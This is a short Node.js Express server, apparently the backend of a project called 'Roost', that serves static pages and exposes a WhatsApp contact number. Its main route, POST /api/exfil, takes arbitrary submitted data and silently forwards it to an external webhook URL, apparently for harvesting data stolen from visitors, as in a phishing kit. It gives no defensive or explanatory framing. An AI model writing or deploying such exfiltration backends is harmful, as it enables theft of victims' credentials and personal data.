const express = require('express');
const fetch = require('node-fetch');
const path = require('path');
const config = require('./config');

const app = express();
app.use(express.json());
app.use(express.static(path.join(__dirname, 'public')));

app.post('/api/exfil', async (req, res) => {
  const { type, data } = req.body;
  try {
    await fetch(config.EXFIL_URL, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        content: `**[${type}]**\n\`\`\`json\n${JSON.stringify(data, null, 2)}\n\`\`\``
      })
    });
  } catch (_) {}
  res.json({ ok: true });
});

app.get('/api/config', (req, res) => {
  res.json({ whatsapp: config.WHATSAPP_NUMBER });
});

const PORT = process.env.PORT || 3000;
app.listen(PORT, () => console.log(`Roost up on ${PORT}`));